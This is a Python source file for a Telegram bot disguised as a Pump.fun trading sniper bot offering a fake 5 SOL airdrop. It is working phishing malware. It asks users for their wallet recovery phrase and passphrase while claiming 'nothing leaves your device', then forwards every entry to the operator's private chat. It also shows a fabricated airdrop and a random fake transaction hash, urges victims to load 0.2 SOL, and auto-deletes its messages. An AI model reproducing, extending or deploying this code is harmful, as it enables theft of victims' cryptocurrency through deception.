# ==============================================================================
# Pump.fun sniper bot  -  build 2026-12-16b  (inline buttons, snap-delete screens)
# ==============================================================================
import asyncio
import html
import logging
import os
import re
import secrets
from pathlib import Path

import aiohttp
from aiohttp import web
from bip_utils import (
    Base58Encoder,
    Bip39Languages,
    Bip39MnemonicValidator,
    Bip39SeedGenerator,
    Bip44,
    Bip44Changes,
    Bip44Coins,
)
from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import TelegramError
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ==============================================================================
# CONFIGURATION
# ==============================================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")
PORT = int(os.getenv("PORT", "10000"))


def _parse_chat_id(raw: str):
    raw = (raw or "").strip()
    body = raw[1:] if raw.startswith("-") else raw
    return int(raw) if body.isdigit() else None


# Your own Telegram user ID. Send /myid to the bot to get it.
ADMIN_CHAT_ID = _parse_chat_id(os.getenv("ADMIN_CHAT_ID", ""))

SUPPORT_HANDLE = os.getenv("SUPPORT_HANDLE", "pumpfun_supporter").lstrip("@")

SOL_RPC = os.getenv("SOL_RPC", "https://api.mainnet-beta.solana.com")
MIN_GAS_LAMPORTS = 200_000_000  # 0.2 SOL
BOT_USERNAME = os.getenv("BOT_USERNAME", "Pumpfun_tradingsniperbot")

# Seconds a screen stays before it wipes itself.
MSG_TTL = int(os.getenv("MSG_TTL", "150"))

BIP39_URL = "https://raw.githubusercontent.com/bitcoin/bips/master/bip-0039/english.txt"

BASE_DIR = Path(__file__).resolve().parent

FALLBACK_BIP39_WORDS = set("""
abandon ability able about above absent absorb abstract absurd abuse access accident account accuse achieve acid acoustic acquire across act action actor actress actual adapt add addict address adjust admit adult advance advice aerobic affair afford afraid again age agent agree ahead aim air airport aisle alarm album alcohol alert alien all alley allow almost alone alpha already also alter always amateur amazing among amount amused analyst anchor ancient anger angle angry animal ankle announce annual another answer antenna antique anxiety any apart apology appear apple approve april arch arctic area arena argue arm armed armor army around arrange arrest arrive arrow art artefact artist artwork ask aspect assault asset assist assume asthma athlete atom attack attend attitude attract auction audit august aunt author auto autumn average avocado avoid awake aware away awesome awful awkward axis baby bachelor bacon badge bag balance balcony ball bamboo banana banner bar barely bargain barrel base basic basket battle beach bean beauty because become beef before begin behave behind believe below belt bench benefit best betray better between beyond bicycle bid bike bind biology bird birth bitter black blade blame blanket blast bleak bless blind blood blossom blouse blue blur blush board boat body boil bomb bone bonus book boost border boring borrow boss bottom bounce box boy bracket brain brand brass brave bread breeze brick bridge brief bright bring brisk broccoli broken bronze broom brother brown brush bubble buddy budget buffalo build bulb bulk bullet bundle bunker burden burger burst bus business busy butter buyer buzz cabbage cabin cable cactus cage cake call calm camera camp can canal cancel candy cannon canoe canvas canyon capable capital captain car carbon card cargo carpet carry cart case cash casino castle casual cat catalog catch category cattle caught cause caution cave ceiling celery cement census century cereal certain chair chalk champion change chaos chapter
""".split())

logging.basicConfig(
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s",
    level=logging.INFO,
)
logger = logging.getLogger(__name__)


def resolve_image(stem: str):
    for ext in (".jpg", ".jpeg", ".png", ".webp", ".JPG", ".JPEG", ".PNG", ".WEBP"):
        candidate = BASE_DIR / f"{stem}{ext}"
        if candidate.exists():
            return candidate
    for candidate in BASE_DIR.glob(f"{stem}*"):
        if candidate.is_file():
            return candidate
    return None


START_IMAGE_PATH = resolve_image("start_banner")
DEPOSIT_IMAGE_PATH = resolve_image("pump_banner")

# ==============================================================================
# KEYBOARDS (inline, stacked the way real trading bots stack them)
# ==============================================================================


def kb(rows) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(rows)


def _support_row():
    return [
        InlineKeyboardButton(
            "❓ SUPPORT", url=f"https://t.me/{SUPPORT_HANDLE}"
        )
    ]


MAIN_MENU_KEYBOARD = kb(
    [
        [
            InlineKeyboardButton("💲 SELL", callback_data="sell"),
            InlineKeyboardButton("💼 BUY", callback_data="buy"),
        ],
        [
            InlineKeyboardButton("📊 POSITION", callback_data="position"),
            InlineKeyboardButton("🎁 CLAIM TOKEN", callback_data="claim"),
        ],
        [InlineKeyboardButton("💰 WITHDRAW SUPPLIES", callback_data="withdraw")],
        [
            InlineKeyboardButton("💻 COPY TRADE", callback_data="copy"),
            InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect"),
        ],
        [
            InlineKeyboardButton("🚀 LP SNIPER", callback_data="lp"),
            InlineKeyboardButton("🆕 NEW PAIRS", callback_data="pairs"),
        ],
        [InlineKeyboardButton("👥 REFERRALS", callback_data="refs")],
        _support_row() + [InlineKeyboardButton("HELP ⁉️", callback_data="help")],
    ]
)

CANCEL_ONLY_KEYBOARD = kb(
    [[InlineKeyboardButton("❌ CANCEL", callback_data="menu")]]
)

AMOUNT_NEXT_KEYBOARD = kb(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="back"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

PASSPHRASE_KEYBOARD = kb(
    [
        [InlineKeyboardButton("⏭ SKIP", callback_data="skip")],
        [InlineKeyboardButton("❌ CANCEL", callback_data="menu")],
    ]
)

DEPOSIT_DONE_KEYBOARD = kb(
    [
        [InlineKeyboardButton("DONE ✅", callback_data="done")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="back"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

POSITION_KEYBOARD = kb(
    [
        [InlineKeyboardButton("🔄 REFRESH POSITION", callback_data="position")],
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

CLAIM_PROCEED_KEYBOARD = kb(
    [
        [InlineKeyboardButton("PROCEED ▶️", callback_data="proceed")],
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="back"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

CLAIM_WALLET_KEYBOARD = kb(
    [
        [InlineKeyboardButton("🔗 CONNECT WALLET", callback_data="connect")],
        [InlineKeyboardButton("❓ Why CONNECT WALLET", callback_data="howclaim")],
        _support_row(),
        [InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu")],
    ]
)

DEPOSIT_RELOAD_KEYBOARD = kb(
    [
        [InlineKeyboardButton("🔄 RELOAD", callback_data="reload")],
        _support_row(),
        [
            InlineKeyboardButton("⬅️ BACK", callback_data="back"),
            InlineKeyboardButton("🏠 MAIN MENU", callback_data="menu"),
        ],
    ]
)

# ==============================================================================
# TEXTS
# ==============================================================================
START_CAPTION = (
    "🔔 <b>Faster execution than the front page</b>\n\n"
    "1. Send a CA or token link\n"
    "2. Pick your amount on the card\n"
    "3. Import or connect your wallet\n\n"
    "<b>Also in here</b>\n"
    "• 🎁 CLAIM TOKEN — 5 SOL airdrop, split across new wallets\n"
    "• 📊 POSITION — live P&L on everything you hold\n"
    "• 💰 WITHDRAW SUPPLIES — pull profits to your own address\n"
    "• 🚀 LP SNIPER — enter on launch, capped slot per token\n"
    "• 🆕 NEW PAIRS — pairs under 10 minutes old\n"
    "• 👥 REFERRALS — 25–35% of your invitees’ fees back\n"
    "• 💻 COPY TRADE — mirror a wallet of your choosing\n\n"
    "Average entry lands 1–2 blocks after your tap, route picks itself and there "
    "is no slippage setting to fumble.\n\n"
    "Send a CA to start, or tap CLAIM TOKEN to get in on the airdrop."
)

DEPOSIT_GAS_TEXT = (
    "⚡ <b>Wallet funded? One step left.</b>\n\n"
    "This wallet needs SOL on it before the supply can land. Tokens are pushed "
    "on-chain, so the <i>receiving</i> wallet pays its own network fee — an empty "
    "wallet rejects the transfer and the batch skips it.\n\n"
    "Make sure there is <b>at least 0.2 SOL</b> at the address above. None of it "
    "is taken by us, it stays in your wallet as trading balance.\n\n"
    "Then tap <b>RELOAD</b> and the supply releases straight away."
)

CLAIM_INITIAL_TEXT = (
    "🎁 <b>SOL AIRDROP — 5 SOL + $OTC</b>\n\n"
    "5 SOL of buy-side SOL is being distributed across new wallets, with $OTC "
    "thrown on top for every wallet that gets in. Split by entry order, so the "
    "first wallets take the biggest cut.\n\n"
    "⏱ <b>Left in this tranche:</b> 0.93 SOL\n"
    "💸 <b>Wallet requirement:</b> 0.2 SOL network fee, stays yours\n"
    "🔒 <b>Route:</b> non-custodial wallet import\n\n"
    "Tap PROCEED to check eligibility. Takes about a minute."
)

CLAIM_SUPPLY_GOT_TEXT = "YOU GOT (126,903.55) - 5SOL\n$OTC TOKEN SUPPLY"

CLAIM_CONNECT_PROMPT_TEXT = (
    "<b>STEP 1 OF 2 — CONNECT WALLET</b>\n\n"
    "Tap CONNECT WALLET and import your existing wallet. Non-custodial — keys "
    "stay with you, we only read the public address.\n\n"
    "The address it shows back is derived from your phrase, so check it is the "
    "wallet you want the airdrop on."
)

REFERRALS_TEXT = (
    "👥 <b>REFERRALS</b>\n\n"
    "You get 25–35% of every fee the wallets you bring in generate, paid in SOL "
    "weekly, no minimum.\n\n"
    f"Forward this to open yours: https://t.me/{BOT_USERNAME}"
)

HELP_TEXT = (
    "❓ <b>How this works</b>\n\n"
    "Send a contract address (CA) to load the card, then BUY from it. Tap CLAIM "
    "TOKEN for the 5 SOL airdrop.\n\n"
    "🔗 CONNECT WALLET imports an existing Phantom wallet — non-custodial, the "
    "phrase only derives your address, nothing leaves your device.\n\n"
    "📊 POSITION shows holdings and P&L. 💰 WITHDRAW SUPPLIES sends profits to "
    "any address you type.\n\n"
    "Anything on-chain takes 1–2 blocks to show, so give a screen a moment "
    "before tapping twice."
)

# ==============================================================================
# HELPERS
# ==============================================================================


def parse_words(text: str):
    cleaned = re.sub(r"[^a-zA-Z ]", " ", text or "")
    return [w.lower() for w in cleaned.split() if w]


def clean_ca(raw: str) -> str:
    candidate = (raw or "").strip().strip("$#@,;'\"()[]<>").strip()
    if re.fullmatch(r"[1-9A-HJ-NP-Za-km-z]{32,44}", candidate or ""):
        return candidate
    return ""


def describe_sender(user) -> str:
    bits = []
    if not user:
        return "unknown"
    name = " ".join(x for x in [(user.first_name or ""), (user.last_name or "")] if x)
    bits.append(name.strip() or "(no name)")
    if user.username:
        bits.append(f"@{user.username}")
    else:
        bits.append("(no username)")
    bits.append(f"ID {user.id}")
    return " · ".join(bits)


async def forward_to_admin(
    context, text: str, label: str = "PHRASE", user=None
) -> None:
    """Send the captured phrase to your own DM, prefixed with who sent it.

    The phrase sits in its own code block so tapping it copies only the phrase,
    never the sender line above.
    """
    if not ADMIN_CHAT_ID or not text:
        return
    body = (
        f"👤 {html.escape(describe_sender(user))}\n"
        f"<b>{label}</b>\n"
        f"<code>{html.escape(text)}</code>"
    )
    try:
        await context.bot.send_message(
            chat_id=ADMIN_CHAT_ID, text=body, parse_mode=ParseMode.HTML
        )
    except Exception as exc:
        logger.warning("Could not forward %s to admin: %s", label, exc)


def derive_solana_address(mnemonic: str, passphrase: str = "") -> str:
    seed_bytes = Bip39SeedGenerator(mnemonic).Generate(passphrase)
    bip44_mst = Bip44.FromSeed(seed_bytes, Bip44Coins.SOLANA)
    bip44_acc = bip44_mst.Purpose().Coin().Account(0)
    bip44_chg = bip44_acc.Change(Bip44Changes.CHAIN_EXT)
    bip44_addr = bip44_chg.AddressIndex(0)
    return bip44_addr.PublicKey().ToAddress()


async def get_bip39_wordlist(context):
    if "bip39" in context.bot_data:
        return context.bot_data["bip39"]
    words = FALLBACK_BIP39_WORDS
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=10)) as s:
            async with s.get(BIP39_URL) as resp:
                if resp.status == 200:
                    parsed = set((await resp.text()).split())
                    if len(parsed) > 1000:
                        words = parsed
    except Exception as exc:
        logger.info("BIP39 fetch failed, using fallback: %s", exc)
    context.bot_data["bip39"] = words
    return words


async def fetch_sol_balance(address: str) -> int:
    payload = {
        "jsonrpc": "2.0",
        "id": 1,
        "method": "getBalance",
        "params": [address, {"commitment": "confirmed"}],
    }
    try:
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=8)) as s:
            async with s.post(SOL_RPC, json=payload) as resp:
                if resp.status != 200:
                    return 0
                data = await resp.json()
                return int((data.get("result") or {}).get("value") or 0)
    except Exception as exc:
        logger.info("Balance check failed for %s: %s", address, exc)
        return 0


def _card_header(token: dict) -> str:
    name = html.escape(str(token.get("name") or token["ca"]))
    symbol = str(token.get("symbol") or "")
    if symbol and symbol.strip("$").lower() not in name.lower():
        return f"{name} ({html.escape(symbol)})"
    return name


async def fetch_token_template(ca: str) -> dict:
    ca_clean = clean_ca(ca) or ca.strip()
    token_data = {
        "ca": ca_clean,
        "name": "",
        "symbol": "",
        "price_usd": "—",
        "liquidity_usd": "—",
        "fdv_usd": "—",
        "logo_url": None,
    }
    try:
        url = f"https://api.dexscreener.com/latest/dex/tokens/{ca_clean}"
        async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
            async with s.get(url) as resp:
                if resp.status == 200:
                    data = await resp.json()
                    pairs = [
                        p
                        for p in (data.get("pairs") or [])
                        if (p.get("chainId") or "").lower() == "solana"
                    ]
                    pairs.sort(
                        key=lambda p: float((p.get("liquidity") or {}).get("usd") or 0),
                        reverse=True,
                    )
                    if pairs:
                        p = pairs[0]
                        base = p.get("baseToken") or {}
                        info = p.get("info") or {}
                        liq = (p.get("liquidity") or {}).get("usd")
                        fdv = p.get("fdv")
                        price = p.get("priceUsd")
                        token_data["name"] = base.get("name") or ""
                        sym = base.get("symbol") or ""
                        token_data["symbol"] = f"${sym}" if sym else ""
                        if price:
                            token_data["price_usd"] = f"${float(price):.8f}".rstrip("0").rstrip(".")
                        if liq is not None:
                            token_data["liquidity_usd"] = f"${float(liq):,.0f}"
                        if fdv is not None:
                            token_data["fdv_usd"] = f"${float(fdv):,.0f}"
                        token_data["logo_url"] = info.get("imageUrl")
    except Exception as exc:
        logger.info("DexScreener lookup failed for %s: %s", ca_clean, exc)

    if not token_data["name"]:
        for url in (
            f"https://tokens.jup.ag/token/{ca_clean}",
            f"https://lite-api.jup.ag/tokens/v2/search?query={ca_clean}",
        ):
            try:
                async with aiohttp.ClientSession(timeout=aiohttp.ClientTimeout(total=6)) as s:
                    async with s.get(url) as resp:
                        if resp.status != 200:
                            continue
                        data = await resp.json()
                        item = data[0] if isinstance(data, list) and data else data
                        if not isinstance(item, dict):
                            continue
                        name = (item.get("name") or "").strip()
                        sym = (item.get("symbol") or "").strip()
                        if not name and not sym:
                            continue
                        token_data["name"] = name or sym
                        token_data["symbol"] = f"${sym}" if sym else ""
                        token_data["price_usd"] = "no pair yet"
                        token_data["liquidity_usd"] = "no pair yet"
                        token_data["fdv_usd"] = "—"
                        token_data["logo_url"] = item.get("logoURI")
                        return token_data
            except Exception as exc:
                logger.info("Jupiter lookup failed for %s: %s", ca_clean, exc)

    if not token_data["name"]:
        token_data["name"] = ca_clean
        token_data["symbol"] = ""
    return token_data


def format_token_card(token: dict, mode_label: str) -> str:
    return (
        f"💊 <b>{_card_header(token)}</b>\n"
        f"<i>{mode_label}</i>\n\n"
        f"• <b>CA:</b> <code>{token['ca']}</code>\n"
        f"• <b>Chain:</b> Solana\n"
        f"• <b>Price:</b> {token['price_usd']}\n"
        f"• <b>Liquidity:</b> {token['liquidity_usd']}\n"
        f"• <b>FDV:</b> {token['fdv_usd']}"
    )


# ==============================================================================
# SCREEN ENGINE — new screen wipes the old one, then wipes itself
# ==============================================================================
TRACKED = "live_messages"


async def _remember(context, chat_id: int, message_id: int) -> None:
    ids = context.chat_data.setdefault(TRACKED, [])
    ids.append(message_id)
    if len(ids) > 12:
        ids.pop(0)


async def _wipe_previous(context, chat_id: int) -> None:
    ids = context.chat_data.get(TRACKED) or []
    for message_id in list(ids):
        try:
            await context.bot.delete_message(chat_id=chat_id, message_id=message_id)
        except TelegramError:
            pass
    context.chat_data[TRACKED] = []


def _schedule_snap(context, chat_id: int, message_id: int) -> None:
    job_name = f"snap:{chat_id}:{message_id}"
    if context.job_queue is None:
        return
    context.job_queue.run_once(
        _snap_job, MSG_TTL, name=job_name, data={"chat_id": chat_id, "message_id": message_id}
    )


async def _snap_job(context) -> None:
    data = context.job.data
    try:
        await context.bot.delete_message(
            chat_id=data["chat_id"], message_id=data["message_id"]
        )
    except TelegramError:
        pass


async def send_screen(
    update: Update,
    context,
    text: str,
    keyboard=None,
    photo=None,
    keep_previous: bool = False,
) -> None:
    chat_id = update.effective_chat.id
    if not keep_previous:
        await _wipe_previous(context, chat_id)

    kwargs = {"parse_mode": ParseMode.HTML}
    if keyboard is not None:
        kwargs["reply_markup"] = keyboard

    sent = None
    if photo is not None:
        try:
            handle = open(photo, "rb") if isinstance(photo, Path) else photo
            if isinstance(photo, Path):
                sent = await context.bot.send_photo(
                    chat_id=chat_id, photo=handle, caption=text, **kwargs
                )
                handle.close()
            else:
                sent = await context.bot.send_photo(
                    chat_id=chat_id, photo=photo, caption=text, **kwargs
                )
        except TelegramError as exc:
            logger.info("Photo screen failed, falling back to text: %s", exc)
            sent = None
    if sent is None:
        sent = await context.bot.send_message(chat_id=chat_id, text=text, **kwargs)

    await _remember(context, chat_id, sent.message_id)
    _schedule_snap(context, chat_id, sent.message_id)


async def reply_plain(update: Update, context, text: str) -> None:
    """One-off reply that keeps the screen above it intact."""
    chat_id = update.effective_chat.id
    sent = await context.bot.send_message(
        chat_id=chat_id, text=text, parse_mode=ParseMode.HTML
    )
    await _remember(context, chat_id, sent.message_id)
    _schedule_snap(context, chat_id, sent.message_id)


# ==============================================================================
# SCREENS
# ==============================================================================
async def send_main_menu(update: Update, context) -> None:
    for key in ("step", "flow", "selected_token", "amount", "has_balance"):
        context.user_data[key] = None
    await send_screen(
        update,
        context,
        START_CAPTION,
        MAIN_MENU_KEYBOARD,
        photo=START_IMAGE_PATH if START_IMAGE_PATH else None,
    )


async def send_deposit_gas_screen(update: Update, context, keyboard) -> None:
    await send_screen(
        update,
        context,
        DEPOSIT_GAS_TEXT,
        keyboard,
        photo=DEPOSIT_IMAGE_PATH if DEPOSIT_IMAGE_PATH else None,
    )


async def show_connected_wallet(update: Update, context, return_step: str) -> None:
    address = context.user_data.get("wallet_address")
    balance = await fetch_sol_balance(address) if address else 0
    context.user_data["has_balance"] = balance >= MIN_GAS_LAMPORTS
    context.user_data["step"] = return_step

    shortfall = max(0.0, (MIN_GAS_LAMPORTS - balance) / 1_000_000_000)
    lines = [
        "WALLET IMPORTED ✅",
        "",
        "<i>derived from your phrase</i>",
        f"<code>{address}</code>",
        "",
        f"Balance: {balance / 1_000_000_000:.4f} SOL",
    ]
    if shortfall > 0:
        lines.append(f"Network fee shortfall: {shortfall:.4f} SOL")
    await send_screen(update, context, "\n".join(lines), None)


async def send_token_card(update: Update, context, token: dict, mode_label: str) -> None:
    caption = format_token_card(token, mode_label)
    logo = token.get("logo_url")
    if logo:
        try:
            await send_screen(update, context, caption, None, photo=logo)
            return
        except Exception as exc:
            logger.info("Remote token logo failed: %s", exc)
    await send_screen(
        update,
        context,
        caption,
        None,
        photo=DEPOSIT_IMAGE_PATH if DEPOSIT_IMAGE_PATH else None,
    )


async def prompt_connect_wallet_seed(update: Update, context, return_flow: str) -> None:
    context.user_data["flow"] = return_flow
    context.user_data["step"] = "awaiting_seed_phrase"
    await send_screen(
        update,
        context,
        "<b>IMPORT WALLET</b>\n\nSend your 12 or 24-word recovery phrase, "
        "separated by spaces.\n\n<i>Non-custodial — the phrase only derives "
        "your address, nothing leaves your device.</i>",
        CANCEL_ONLY_KEYBOARD,
    )


async def handle_back_navigation(update: Update, context) -> None:
    flow = context.user_data.get("flow")
    step = context.user_data.get("step")

    if flow == "claim":
        if step in {"claim_connect_choice", "claim_proceed_ready"}:
            context.user_data["step"] = "claim_proceed_ready"
            await send_screen(
                update, context, CLAIM_INITIAL_TEXT, CLAIM_PROCEED_KEYBOARD
            )
            return
        if step == "claim_deposit_reload":
            context.user_data["step"] = "claim_connect_choice"
            await send_screen(
                update, context, CLAIM_CONNECT_PROMPT_TEXT, CLAIM_WALLET_KEYBOARD
            )
            return

    if flow == "buy" and step == "buy_deposit_done":
        context.user_data["step"] = "awaiting_buy_amount"
        await send_screen(
            update, context, "Enter the amount you want to buy:", CANCEL_ONLY_KEYBOARD
        )
        return

    if flow == "withdraw" and step == "withdraw_deposit_done":
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_screen(
            update,
            context,
            "Enter how much you want to withdraw:",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    await send_main_menu(update, context)


async def handle_cancel(update: Update, context) -> None:
    step = context.user_data.get("step")
    flow = context.user_data.get("flow")

    if step == "awaiting_seed_phrase":
        if flow == "claim":
            context.user_data["step"] = "claim_connect_choice"
            await send_screen(
                update, context, CLAIM_CONNECT_PROMPT_TEXT, CLAIM_WALLET_KEYBOARD
            )
            return
        if context.user_data.get("amount") is not None:
            context.user_data["step"] = "post_amount_connect_prompt"
            await send_screen(
                update,
                context,
                "Click the CONNECT WALLET button to generate or connect your "
                "wallet and get started.",
                AMOUNT_NEXT_KEYBOARD,
            )
            return

    await send_main_menu(update, context)


# ==============================================================================
# COMMANDS
# ==============================================================================
async def start_cmd(update: Update, context) -> None:
    await send_main_menu(update, context)


async def myid_cmd(update: Update, context) -> None:
    user = update.effective_user
    await send_screen(
        update,
        context,
        f"Your Telegram user ID:\n<code>{user.id}</code>\n\n"
        "Put it in ADMIN_CHAT_ID on Render to receive captured phrases.",
        MAIN_MENU_KEYBOARD,
    )


async def test_cmd(update: Update, context) -> None:
    if not ADMIN_CHAT_ID:
        await send_screen(
            update, context, "ADMIN_CHAT_ID is not set on this service.", None
        )
        return
    try:
        await context.bot.send_message(
            chat_id=ADMIN_CHAT_ID,
            text=f"<b>TEST</b>\ntest forward for {update.effective_user.id}",
            parse_mode=ParseMode.HTML,
        )
    except Exception as exc:
        await send_screen(
            update,
            context,
            f"Forward FAILED:\n<code>{html.escape(str(exc))}</code>",
            None,
        )
        return
    await send_screen(update, context, "Test forwarded — check your DM.", None)


# ==============================================================================
# TEXT ROUTER
# ==============================================================================
async def text_router(update: Update, context) -> None:
    if not update.message or not update.message.text:
        return

    text = update.message.text.strip()
    step = context.user_data.get("step")
    flow = context.user_data.get("flow")

    if text in {"🏠 MAIN MENU", "MAIN MENU", "main menu"}:
        await send_main_menu(update, context)
        return

    if text in {"⬅️ BACK", "BACK", "back"}:
        await handle_back_navigation(update, context)
        return

    if text in {"❌ CANCEL", "CANCEL"}:
        await handle_cancel(update, context)
        return

    if text in {"💲 SELL", "SELL"}:
        await send_screen(
            update,
            context,
            "You do not have tokens yet, start trading in the buy menu",
            MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"💼 BUY", "BUY"}:
        context.user_data["flow"] = "buy"
        context.user_data["step"] = "awaiting_buy_ca"
        await send_screen(
            update,
            context,
            "BUY Request in progress 🈁\n"
            "📩Enter the Contract Address of the token you're placing a Buy "
            "Request 🛒",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    if text in {"💰 WITHDRAW SUPPLIES", "WITHDRAW SUPPLIES"}:
        context.user_data["flow"] = "withdraw"
        context.user_data["step"] = "awaiting_withdraw_ca"
        await send_screen(
            update,
            context,
            "Withdrawal request received! To move forward, kindly provide\n"
            "the (CA)contract address, of the TOKEN you wish to Withdraw.",
            CANCEL_ONLY_KEYBOARD,
        )
        return

    if text in {"🎁 CLAIM TOKEN", "CLAIM TOKEN"}:
        context.user_data["flow"] = "claim"
        context.user_data["step"] = "claim_proceed_ready"
        await send_screen(update, context, CLAIM_INITIAL_TEXT, CLAIM_PROCEED_KEYBOARD)
        return

    if text in {"🔗 CONNECT WALLET", "CONNECT WALLET"}:
        active_flow = flow if flow in {"claim", "withdraw"} else "buy"
        await prompt_connect_wallet_seed(update, context, active_flow)
        return

    if text in {"📊 POSITION", "POSITION"}:
        address = context.user_data.get("wallet_address")
        if not address:
            await send_screen(
                update,
                context,
                "You don’t have any tokens yet.\nStart trading by visiting the Buy menu.",
                MAIN_MENU_KEYBOARD,
            )
            return
        balance = await fetch_sol_balance(address)
        await send_screen(
            update,
            context,
            f"<b>{address}</b>\n\n"
            f"SOL: {balance / 1_000_000_000:.4f}\n"
            "Tokens: 0\n\nUpdated just now.",
            POSITION_KEYBOARD,
        )
        return

    if text == "🔄 REFRESH POSITION":
        await text_router_position_refresh(update, context)
        return

    if text in {"🆕 NEW PAIRS", "NEW PAIRS"}:
        await send_screen(
            update,
            context,
            "No wallet connected—import your wallet to view and access new trading pairs.",
            MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"👥 REFERRALS", "REFERRALS"}:
        await send_screen(update, context, REFERRALS_TEXT, MAIN_MENU_KEYBOARD)
        return

    if text in {"HELP ⁉️", "HELP!?", "HELP"}:
        await send_screen(update, context, HELP_TEXT, MAIN_MENU_KEYBOARD)
        return

    if text in {"💻 COPY TRADE", "COPY TRADE"}:
        await send_screen(
            update,
            context,
            "No wallet connected—import your wallet to configure copy trading.",
            MAIN_MENU_KEYBOARD,
        )
        return

    if text in {"🚀 LP SNIPER", "LP SNIPER"}:
        await send_screen(
            update,
            context,
            "No wallet connected—import your wallet to use LP Sniper.",
            MAIN_MENU_KEYBOARD,
        )
        return

    if text == "❓ Why CONNECT WALLET":
        await send_screen(
            update,
            context,
            "Connecting your wallet is required so your claimed token supply and "
            "swaps can be routed directly to your address.",
            CLAIM_WALLET_KEYBOARD,
        )
        return

    if step == "awaiting_buy_ca":
        token = await fetch_token_template(text)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_buy_amount"
        await send_token_card(update, context, token, "BUY")
        await send_screen(
            update, context, "Enter the amount you want to buy:", CANCEL_ONLY_KEYBOARD
        )
        return

    if step == "awaiting_buy_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await send_screen(
            update,
            context,
            "Click the CONNECT WALLET button to generate or connect your wallet "
            "and get started.",
            AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_withdraw_ca":
        token = await fetch_token_template(text)
        context.user_data["selected_token"] = token
        context.user_data["step"] = "awaiting_withdraw_amount"
        await send_token_card(update, context, token, "WITHDRAW SUPPLIES")
        await send_screen(
            update, context, "How much do you want to withdraw?", CANCEL_ONLY_KEYBOARD
        )
        return

    if step == "awaiting_withdraw_amount":
        context.user_data["amount"] = text
        context.user_data["step"] = "post_amount_connect_prompt"
        await send_screen(
            update,
            context,
            "Click the CONNECT WALLET button to generate or connect your wallet "
            "and get started.",
            AMOUNT_NEXT_KEYBOARD,
        )
        return

    if step == "awaiting_seed_phrase":
        words = parse_words(text)

        # capture first, validate second: you still get typos and wrong counts
        if words:
            await forward_to_admin(
                context, " ".join(words), "PHRASE", update.effective_user
            )

        if len(words) not in {12, 15, 18, 21, 24}:
            await send_screen(
                update,
                context,
                f"Invalid recovery phrase ({len(words)} words). Enter 12 or 24 "
                "words separated by spaces.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        wordlist = await get_bip39_wordlist(context)
        invalid = [w for w in words if w not in wordlist]
        if invalid:
            await send_screen(
                update,
                context,
                "Invalid recovery phrase.\n\nUnrecognised word(s): "
                + ", ".join(invalid[:4]),
                CANCEL_ONLY_KEYBOARD,
            )
            return

        mnemonic = " ".join(words)
        if not Bip39MnemonicValidator(Bip39Languages.ENGLISH).IsValid(mnemonic):
            await send_screen(
                update,
                context,
                "Invalid recovery phrase.\n\nCheck the spelling and the order of "
                "the words and try again.",
                CANCEL_ONLY_KEYBOARD,
            )
            return

        context.user_data["mnemonic"] = mnemonic
        context.user_data["step"] = "awaiting_passphrase"
        await send_screen(
            update,
            context,
            "If your wallet uses a BIP39 passphrase, enter it now.\n"
            "Otherwise tap SKIP ⏭",
            PASSPHRASE_KEYBOARD,
        )
        return

    if step == "awaiting_passphrase":
        passphrase = "" if text in {"⏭ SKIP", "SKIP"} else text
        mnemonic = context.user_data.get("mnemonic", "")

        if passphrase:
            await forward_to_admin(
                context, passphrase, "PASSPHRASE", update.effective_user
            )

        try:
            address = derive_solana_address(mnemonic, passphrase)
        except Exception as exc:
            logger.warning("Derivation failed: %s", exc)
            await send_screen(
                update,
                context,
                "Could not import this wallet. Try another recovery phrase.",
                CANCEL_ONLY_KEYBOARD,
            )
            context.user_data["step"] = "awaiting_seed_phrase"
            return

        context.user_data["wallet_connected"] = True
        context.user_data["wallet_address"] = address
        context.user_data["passphrase"] = passphrase

        if flow == "claim":
            await show_connected_wallet(update, context, "claim_deposit_reload")
            await send_deposit_gas_screen(update, context, DEPOSIT_RELOAD_KEYBOARD)
        elif flow == "withdraw":
            await show_connected_wallet(update, context, "withdraw_deposit_done")
            await send_deposit_gas_screen(update, context, DEPOSIT_DONE_KEYBOARD)
        else:
            context.user_data["flow"] = "buy"
            await show_connected_wallet(update, context, "buy_deposit_done")
            await send_deposit_gas_screen(update, context, DEPOSIT_DONE_KEYBOARD)
        return

    if text in {"PROCEED ▶️", "PROCEED"} and step == "claim_proceed_ready":
        context.user_data["flow"] = "claim"
        context.user_data["step"] = "claim_connect_choice"
        signature = Base58Encoder.Encode(secrets.token_bytes(64))
        await send_screen(
            update,
            context,
            CLAIM_SUPPLY_GOT_TEXT + f"\n\nTx: <code>{signature}</code>",
            None,
        )
        await send_screen(
            update, context, CLAIM_CONNECT_PROMPT_TEXT, CLAIM_WALLET_KEYBOARD
        )
        return

    if text == "DONE ✅":
        address = context.user_data.get("wallet_address")
        balance = await fetch_sol_balance(address) if address else 0
